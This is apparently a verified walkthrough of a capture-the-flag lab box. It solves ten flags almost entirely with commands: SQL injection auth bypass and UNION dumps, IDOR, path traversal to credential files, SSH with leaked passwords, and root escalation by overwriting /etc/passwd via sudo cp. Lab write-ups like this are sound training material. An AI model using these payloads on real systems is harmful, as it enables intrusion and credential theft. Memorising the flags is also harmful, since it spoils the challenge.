# Build Two: The Relaunch — live walkthrough

Verified for real on 2026-12-17: provisioned a real instance through
`ctf-orchestrator` (`docker` backend) with a throwaway `team_secret`,
walked every stage via genuine exploitation, and cross-checked all 10
flag values against the platform's HMAC formula. **No box bugs found;
nothing changed** (one dead end in my own first attempt at Flag 9 —
`sudo cp file /tmp/copy` inherits the source's restrictive mode through
umask, so the copy was still root-only; `sudo cp file /dev/stdout`
is the correct technique and worked immediately).

## Full verified chain

```
docker run -d -e CTF_SECRET=<team_secret> -p 5000:5000 -p 22:22 ctf-boxes/palimpsest-beginner-relaunch:latest
```

**Flag 1** — leftover internal checklist still in the webroot:
```
curl http://<host>:5000/staging/release-checklist.txt
```

**Flag 2** — IDOR (Build One's bug class, never actually fixed):
```
curl http://<host>:5000/api/reviews/102
```

**Flag 3** — login is built with unparameterized SQL; a classic
auth-bypass payload logs in as the first matching row without knowing
any password:
```
curl -X POST http://<host>:5000/login \
  -d "username=admin' OR '1'='1' -- &password=x"
```

**Flag 4** — `/search` is equally unparameterized and UNION-injectable
(3 columns: id, name/body, price — match types/arity to the `products`
table and reuse the slot for `users.notes`):
```
curl -G http://<host>:5000/search --data-urlencode \
  "q=% UNION SELECT id, notes, password FROM users-- "
# -> ops_lead's row: Flag 4 + the ops_lead DB password (RelaunchOps2019!, unused elsewhere)
```

**Flags 5 & 6** — `/invoice?file=` does zero path sanitization:
```
curl "http://<host>:5000/invoice?file=../data/staging_notes.txt"      # Flag 5
curl "http://<host>:5000/invoice?file=../../../opt/deploy_credentials.txt"  # Flag 6 + deploy's SSH password
```

**Flags 7 & 8** — SSH in with the leaked deploy credential:
```
ssh deploy@<host>   # password: Relaunch2019!
cat user.txt    # Flag 7
cat notes.txt   # Flag 8 + the sudo/cp hint
sudo -l         # (ALL) NOPASSWD: /usr/bin/cp
```

**Flag 9** — GTFOBins `cp`, read a root-only file by copying it to
`/dev/stdout` (copying to a new file instead just inherits the
source's restrictive mode through umask and stays unreadable):
```
sudo cp /var/log/palimpsest_ops.log /dev/stdout
```

**Flag 10** — GTFOBins `cp`, full root via an `/etc/passwd` overwrite
(cp has no exec capability on its own, so the escalation path is
rewriting a file root trusts, not copying a SUID binary):
```
cp /etc/passwd /tmp/passwd.bak
HASH=$(openssl passwd -1 -salt xyz rootme)
sed "s#^root:[^:]*:#root:${HASH}:#" /etc/passwd > /tmp/passwd.new
sudo cp /tmp/passwd.new /etc/passwd
su root   # password: rootme
cat /root/root.txt
```

All 10 values matched the independently-computed HMAC formula exactly.
